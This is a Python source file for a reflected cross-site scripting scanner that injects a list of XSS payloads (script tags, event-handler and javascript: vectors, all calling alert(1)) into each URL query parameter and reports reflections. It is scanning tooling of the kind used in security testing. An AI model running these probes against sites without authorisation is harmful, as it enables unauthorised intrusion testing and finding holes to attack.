#!/usr/bin/env python3
# modules/scanner/xss.py - Reflected XSS scanner

from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from utils.color import green, red, yellow, cyan
from utils.http import get

PAYLOADS = [
    "<script>alert(1)</script>",
    "\"><script>alert(1)</script>",
    "'\"><img src=x onerror=alert(1)>",
    "<svg/onload=alert(1)>",
    "<body onload=alert(1)>",
    "<img src=x onerror=alert(1)>",
    "<details open ontoggle=alert(1)>",
    "javascript:alert(1)",
    "'-alert(1)-'",
    "\"-alert(1)-\"",
    "<iframe src=\"javascript:alert(1)\">",
    "<math><mtext></mtext><table><mglyph><style><!--</style><img title=\"--&gt;&lt;img src=1 onerror=alert(1)\">",
]

def inject(url, param, payload):
    parsed = urlparse(url)
    qs = parse_qs(parsed.query)
    qs[param] = [payload]
    new_query = urlencode(qs, doseq=True)
    return urlunparse((parsed.scheme, parsed.netloc, parsed.path, parsed.params, new_query, parsed.fragment))

def run(url):
    print(cyan(f"\n[+] XSS scanner → {url}"))
    parsed = urlparse(url)
    qs = parse_qs(parsed.query)
    if not qs:
        print(yellow("[*] No query parameters. Use URL like ?q=test"))
        return []

    found = []
    for param in qs:
        print(yellow(f"[*] Testing param: {param}"))
        for p in PAYLOADS:
            test_url = inject(url, param, p)
            r = get(test_url, timeout=8)
            if r is None:
                continue
            # simple reflection check
            if p in r.text or p.replace(" ", "") in r.text.replace(" ", ""):
                # check if inside a context that can execute
                if any(tag in r.text.lower() for tag in ["<script", "onerror", "onload", "ontoggle", "javascript:"]):
                    print(green(f"[+] Reflected XSS → {param}"))
                    print(green(f"    payload: {p}"))
                    print(green(f"    url: {test_url}"))
                    found.append({"param": param, "payload": p, "url": test_url})
                    break
    if not found:
        print(red("[-] No reflected XSS found"))
    else:
        print(yellow(f"\n[*] Found {len(found)} XSS"))
    return found

if __name__ == "__main__":
    import sys
    if len(sys.argv) < 2:
        print("Usage: python xss.py <url_with_params>")
        sys.exit(1)
    run(sys.argv[1])
